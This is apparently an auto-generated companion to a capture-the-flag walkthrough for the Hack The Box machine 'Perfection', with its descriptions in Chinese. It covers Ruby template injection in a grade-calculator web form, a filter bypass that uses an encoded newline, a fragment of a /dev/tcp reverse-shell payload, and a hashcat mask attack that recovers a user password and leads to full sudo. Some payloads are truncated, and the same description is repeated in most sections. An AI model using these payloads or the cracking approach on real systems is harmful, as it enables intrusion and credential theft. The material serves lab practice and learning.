# Perfection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4155609FC45EBA6`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Perfection/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Perfection/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** easy

## Description

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell

## Concept

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell

## Objective

Reproduce the documented solution for Perfection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- web 服务
- SSTI - Ruby
- SSTI - Ruby (command 2)
- SSTI - Ruby (command 3)

## Tools

burpsuite, hashcat

## Phases

### analysis: web 服务

使用 Burp Suite 进行抓包

Documented artifact:
POST /weighted-grade-calc HTTP/1.1
Host: {target_ip}
Content-Length: 161
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://{target_ip}
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.160 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://{target_ip}/weighted-grade-calc
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: close

category1=as&grade1=1&weight1=100&category2=as&grade2=1&weight2=0&category3=as&grade3=1&weight3=0&category4=as&grade4=1&weight4=0&category5=as&grade5=1&weight5=0

### analysis: SSTI - Ruby

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell

Documented artifact:
& /dev/tcp/{target_ip}/9999 0>&1'") %>

### analysis: SSTI - Ruby (command 2)

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell

Documented artifact:
abc%0a

### analysis: SSTI - Ruby (command 3)

结合网站所使用的框架 WEBrick 1.7.0 信息，尝试使用 SSTI 进行注入 SSTI (Server Side Template Injection) - HackTricks 对其进行编码处理 然后发包 即可收到回连的 shell

Documented artifact:
POST /weighted-grade-calc HTTP/1.1
Host: {target_ip}
Content-Length: 281
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://{target_ip}
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.160 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://{target_ip}/weighted-grade-calc
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: close

grade1=1&weight1=100&category2=as&grade2=1&weight2=0&category3=as&grade3=1&weight3=0&category4=as&grade4=1&weight4=0&category5=as&grade5=1&weight5=0&category1=abc%0a

### analysis: 环境探测

在其中发现有 .sqlite_history 文件 同时，找到 ./Migration/pupilpath_credentials.db 文件，下载到本地进行数据库读取 在数据库中，有 user 表 暂时无法确定哈希的格式 同时，找到一封邮件 /var/spool/mail/susan

**Expected:** (remote) susan@perfection:/home/susan$ ls -lah
total 48K
drwxr-x--- 7 susan susan 4.0K Feb 26 09:41 .
drwxr-xr-x 3 root  root  4.0K Oct 27 10:36 ..
lrwxrwxrwx 1 root  root     9 Feb 28  2023 .bash_history -> /dev/null
-rw-r--r-- 1 susan susan  220 Feb 27  2023 .bash_logout
-rw-r--r-- 1 susan susan 3.7K Feb 27  2023 .bashrc
drwx------ 2 susan susan 4.0K Oct 27 10:36 .cache
drwx------ 3 susan susan 4.0K Oct 27 10:36 .gnupg
lrwxrwxrwx 1 root  root     9 Feb 28  2023 .lesshst -> /dev/null
drwxrwxr-x 3 susan susan 4.0K Oct 27 10:36 .local
drwxr-xr-x 2 root  root  4.0K Oct 27 10:36 Migration
-rw-r--r-- 1 susan susan  807 Feb 27  2023 .profile
lrwxrwxrwx 1 root  root     9 Feb 28  2023 .python_history -> /dev/null
drwxr-xr-x 4 root  susan 4.0K Oct 27 10:36 ruby_app
lrwxrwxrwx 1 root  root     9 May 14  2023 .sqlite_history -> /dev/null
-rw-r--r-- 1 susan susan    0 Oct 27 06:41 .sudo_as_admin_successful
-rw-r----- 1 root  susan   33 Mar  9 02:04 user.txt
-rw-r--r-- 1 susan susan   39 Oct 17 1
...
Due to our transition to Jupiter Grades because of the PupilPath data breach, I thought we should also migrate our credentials ('our' including the other students

in our class) to the new platfo

### analysis: 密码哈希爆破

得到密码之后，就可以访问 sudo 了

```bash
PS D:\_Tools\hashcat-6.2.6> .\hashcat.exe -m 1400 -a 3 abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f susan_nasus_?d?d?d?d?d?d?d?d?d --show
abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f:susan_nasus_413759210
```

**Expected:** (remote) susan@perfection:/var/spool/mail$ sudo -l
[sudo] password for susan: 
Matching Defaults entries for susan on perfection:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User susan may run the following commands on perfection:
    (ALL : ALL) ALL

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Perfection/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Perfection/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
